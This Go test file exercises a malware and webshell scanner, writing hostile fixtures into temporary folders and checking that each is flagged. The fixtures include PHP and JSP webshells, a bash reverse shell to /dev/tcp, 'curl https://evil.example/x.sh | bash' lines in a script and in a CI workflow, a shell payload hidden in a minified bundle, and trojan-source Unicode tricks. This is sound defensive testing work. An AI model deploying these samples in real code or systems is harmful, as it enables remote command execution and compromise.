package filescan_test

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/omni-line/omni-audit/internal/filescan"
	"github.com/omni-line/omni-audit/internal/match"
)

func write(t *testing.T, path, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func kinds(res filescan.Result) map[string]int {
	out := map[string]int{}
	for _, fh := range res.Hits {
		for _, h := range fh.Hits {
			out[h.Kind]++
		}
	}
	return out
}

func TestPHPWebshellPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "shell.php"), `<?php
eval(base64_decode($_POST['cmd']));
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	k := kinds(res)
	if k[filescan.KindPHPWebshell] == 0 {
		t.Fatalf("expected php_webshell, got %v", k)
	}
}

func TestPHPBenignNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "index.php"), `<?php
echo htmlspecialchars($_GET['name'] ?? '');
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("benign PHP flagged: %+v", res.Hits)
	}
}

func TestJSEvalPayloadPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "payload.js"), `
const code = Buffer.from('YWxlcnQoMSk=', 'base64').toString();
eval(code);
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSEval] == 0 {
		t.Fatalf("expected js_eval_payload, got %v", kinds(res))
	}
}

func TestJSBenignNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "app.js"), `
export function greet(name) {
  return 'hello ' + name;
}
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("benign JS flagged: %+v", res.Hits)
	}
}

func TestPythonExecPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "dropper.py"), `
import base64
exec(base64.b64decode('cHJpbnQoMSk='))
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindPyExec] == 0 {
		t.Fatalf("expected python_exec, got %v", kinds(res))
	}
}

func TestShellReversePositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "rev.sh"), `#!/bin/bash
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindShellReverse] == 0 {
		t.Fatalf("expected shell_reverse, got %v", kinds(res))
	}
}

func TestShellDownloadPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "get.sh"), `#!/bin/sh
curl https://evil.example/x.sh | bash
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindShellDownload] == 0 {
		t.Fatalf("expected shell_download_exec, got %v", kinds(res))
	}
}

func TestCIWorkflowPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ".github", "workflows", "pwn.yml"), `
name: x
on: push
jobs:
  b:
    runs-on: ubuntu-latest
    steps:
      - run: curl https://evil.example/x.sh | bash
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindCIPersist] == 0 {
		t.Fatalf("expected ci_persistence, got %v", kinds(res))
	}
}

func TestSignatureC99(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "c99.php"), `<?php
/* c99shell */
echo "Safe-mode: ".ini_get('safe_mode');
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindSignature] == 0 {
		t.Fatalf("expected signature, got %v", kinds(res))
	}
}

func TestHashIOCCustom(t *testing.T) {
	root := t.TempDir()
	body := []byte("exact-malware-bytes-for-ioc")
	path := filepath.Join(root, "drop.bin")
	if err := os.WriteFile(path, body, 0o644); err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(body)
	hexSum := hex.EncodeToString(sum[:])
	res, err := filescan.Scan(root, filescan.Options{
		CustomHashes: map[string]struct{}{hexSum: {}},
	})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindHashIOC] == 0 {
		t.Fatalf("expected hash_ioc, got %v", kinds(res))
	}
}

func TestLoadCustomHashes(t *testing.T) {
	root := t.TempDir()
	body := []byte("x")
	sum := sha256.Sum256(body)
	hexSum := hex.EncodeToString(sum[:])
	path := filepath.Join(root, "hashes.txt")
	write(t, path, "# comment\nsha256:"+hexSum+"\n\n")
	got, err := filescan.LoadCustomHashes(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := got[hexSum]; !ok {
		t.Fatalf("missing hash: %v", got)
	}
}

func TestMagicMismatchELF(t *testing.T) {
	root := t.TempDir()
	elf := append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 60)...)
	path := filepath.Join(root, "photo.jpg")
	if err := os.WriteFile(path, elf, 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindMagicMismatch] == 0 {
		t.Fatalf("expected magic_mismatch, got %v", kinds(res))
	}
}

func TestMagicMismatchPHPAsImage(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "logo.png"), "<?php system($_GET['c']); ?>")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindMagicMismatch] == 0 {
		t.Fatalf("expected magic_mismatch, got %v", kinds(res))
	}
}

func TestRealPNGNegative(t *testing.T) {
	root := t.TempDir()
	// Minimal valid-looking PNG header (not a full image).
	png := []byte{0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0}
	if err := os.WriteFile(filepath.Join(root, "ok.png"), png, 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("real PNG flagged: %+v", res.Hits)
	}
}

func TestTrojanSourceBidi(t *testing.T) {
	root := t.TempDir()
	// RLO character between tokens.
	body := "func access() bool {\n  return true\u202E // important\n}\n"
	write(t, filepath.Join(root, "auth.go"), body)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] == 0 {
		t.Fatalf("expected trojan_source, got %v", kinds(res))
	}
}

func TestEntropyWithSink(t *testing.T) {
	root := t.TempDir()
	encoded := strings.Repeat("ABcdEF012345/+", 80) // long high-ish entropy-ish base64-like
	write(t, filepath.Join(root, "obf.js"), "eval('"+encoded+"');\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	k := kinds(res)
	// May also hit js_eval depending on decode patterns; entropy+sink is required here.
	if k[filescan.KindHighEntropy] == 0 && k[filescan.KindJSEval] == 0 {
		t.Fatalf("expected high_entropy or js_eval, got %v", k)
	}
}

func TestMinJSSkippedForEntropy(t *testing.T) {
	root := t.TempDir()
	encoded := strings.Repeat("ABcdEF012345/+", 80)
	write(t, filepath.Join(root, "vendor.min.js"), "eval('"+encoded+"');\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindHighEntropy] != 0 {
		t.Fatalf("min.js should skip entropy: %+v", res.Hits)
	}
}

func TestUploadScriptPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "uploads", "x.php"), `<?php echo 'ok'; ?>`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindUploadScript] == 0 {
		t.Fatalf("expected upload_script, got %v", kinds(res))
	}
}

func TestExclude(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "bad", "shell.php"), `<?php eval(base64_decode($_POST['x'])); ?>`)
	ex, err := match.Compile("bad")
	if err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{Exclude: ex})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("excluded path flagged: %+v", res.Hits)
	}
}

func TestScansNodeModulesForPayloads(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "node_modules", "evil", "x.js"), `
eval(Buffer.from('YQ==', 'base64').toString());
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSEval] == 0 {
		t.Fatalf("node_modules payloads should be scanned: %v", kinds(res))
	}
}

func TestMissingRootErrors(t *testing.T) {
	_, err := filescan.Scan(filepath.Join(t.TempDir(), "no-such"), filescan.Options{})
	if err == nil {
		t.Fatal("expected error for missing root")
	}
}

func TestPHPSanitizeNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "search.php"), `<?php
$q = preg_replace('/[^a-z]/', '', $_GET['q']);
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("benign preg_replace flagged: %+v", res.Hits)
	}
}

func TestJSRegExpExecNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "utils.ts"), `
export function strip(s: string) {
  const m = /[\u0300-\u036f]/g.exec(s);
  return m;
}
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("RegExp.exec flagged: %+v", res.Hits)
	}
}

func TestPersianZWNJNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "fa.json"), "{\"hi\":\"\u0645\u06cc\u200c\u062e\u0648\u0627\u0647\u0645\"}")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] != 0 {
		t.Fatalf("Persian ZWNJ flagged: %+v", res.Hits)
	}
}

func TestREADMEPHPNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "README.md"), "# Example\n\n```php\n<?php echo 1;\n```\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindMagicMismatch] != 0 {
		t.Fatalf("README php sample flagged: %+v", res.Hits)
	}
}

func TestUploadJSPPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "uploads", "cmd.jsp"), `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindUploadScript] == 0 {
		t.Fatalf("expected upload_script for jsp: %v", kinds(res))
	}
}

func TestLargeFileHashedForIOC(t *testing.T) {
	root := t.TempDir()
	// Build a file larger than MaxScanSize with a known full-file hash.
	body := make([]byte, 0, filescan.MaxScanSize+4)
	body = append(body, 0x7f, 'E', 'L', 'F')
	body = append(body, bytes.Repeat([]byte{0x41}, filescan.MaxScanSize)...)
	path := filepath.Join(root, "logo.png")
	if err := os.WriteFile(path, body, 0o644); err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(body)
	res, err := filescan.Scan(root, filescan.Options{
		CustomHashes: map[string]struct{}{hex.EncodeToString(sum[:]): {}},
	})
	if err != nil {
		t.Fatal(err)
	}
	k := kinds(res)
	if k[filescan.KindHashIOC] == 0 {
		t.Fatalf("expected hash_ioc on large file, got %v", k)
	}
	if k[filescan.KindMagicMismatch] == 0 {
		t.Fatalf("expected magic_mismatch on large ELF-as-png, got %v", k)
	}
	if len(res.Problems) == 0 {
		t.Fatal("expected truncated-file problem")
	}
}

func TestPregReplaceEPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "e.php"), `<?php
preg_replace('/.*/e', $_GET['x']);
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindPHPWebshell] == 0 {
		t.Fatalf("expected php_webshell for /e, got %v", kinds(res))
	}
}

func TestPregReplaceBracketEPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "brace.php"), `<?php
preg_replace('{.*}e', $_GET['x']);
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindPHPWebshell] == 0 {
		t.Fatalf("expected php_webshell for { }e, got %v", kinds(res))
	}
}

func TestCorrelationWindowLongFile(t *testing.T) {
	root := t.TempDir()
	var far strings.Builder
	far.WriteString("eval(x);\n")
	for i := 0; i < 60; i++ {
		far.WriteString("const n = 1;\n")
	}
	far.WriteString("Buffer.from('YQ==', 'base64');\n")
	write(t, filepath.Join(root, "far.js"), far.String())
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSEval] != 0 {
		t.Fatalf("distant eval+decode should not correlate: %+v", res.Hits)
	}

	var near strings.Builder
	near.WriteString("eval(x);\n")
	for i := 0; i < 8; i++ {
		near.WriteString("const n = 1;\n")
	}
	near.WriteString("Buffer.from('YQ==', 'base64');\n")
	for i := 0; i < 60; i++ {
		near.WriteString("const pad = 1;\n")
	}
	write(t, filepath.Join(root, "near.js"), near.String())
	res, err = filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSEval] == 0 {
		t.Fatalf("nearby eval+decode should correlate: %v", kinds(res))
	}
}

func TestLongMinifiedLinePositive(t *testing.T) {
	root := t.TempDir()
	payload := `require("child_process").exec("curl http://x.example/s.sh | sh");`
	body := strings.Repeat("var a=1;", 1200) + payload
	write(t, filepath.Join(root, "bundle.min.js"), body)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSShell] == 0 {
		t.Fatalf("payload after 8KiB of minified line should still match: %v", kinds(res))
	}
}

func TestDTSCredentialNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "util.d.ts"), `
/** Given an example .env file see https://example.com */
export function parseEnv(s: string): Record<string, string>;
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf(".d.ts flagged: %+v", res.Hits)
	}
}

func TestDenyListEnvNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "config.js"), `
export const DENY = [".env", ".npmrc", ".git-credentials"];
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSExfil] != 0 {
		t.Fatalf("deny-list alone flagged: %+v", res.Hits)
	}
}

func TestBOMInStringNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "bom.js"), "const BOM = \"\ufeff\";\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] != 0 {
		t.Fatalf("BOM string literal flagged: %+v", res.Hits)
	}
}

func TestZWAfterRegexLiteralPositive(t *testing.T) {
	root := t.TempDir()
	// A quote inside a regex must not hide ZWSP between identifier characters.
	write(t, filepath.Join(root, "evil.js"), "const q = /\"/;\nconst admin\u200bx = true;\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] == 0 {
		t.Fatal("ZWSP in identifier after regex literal should flag")
	}
}

func TestZWSPAloneInStringNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "ui.js"), "const s = `\u200b`;\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] != 0 {
		t.Fatalf("lone ZWSP in string flagged: %+v", res.Hits)
	}
}

func TestZWInJSONNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "msg.json"), "{\"ko\":\"a\u200bb\"}")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] != 0 {
		t.Fatalf("JSON ZWSP flagged: %+v", res.Hits)
	}
}

func TestZWInIdentifierPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "evil.js"), "const foo\u200bbar = 1;\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] == 0 {
		t.Fatal("ZWSP in identifier should flag")
	}
}

func BenchmarkMinifiedBundle(b *testing.B) {
	root := b.TempDir()
	line := strings.Repeat("export const x=1;", 8000) // ~128KiB one-liner
	body := line + "\n" + line + "\n"
	path := filepath.Join(root, "bundle.min.js")
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		b.Fatal(err)
	}
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		if _, err := filescan.Scan(root, filescan.Options{}); err != nil {
			b.Fatal(err)
		}
	}
}
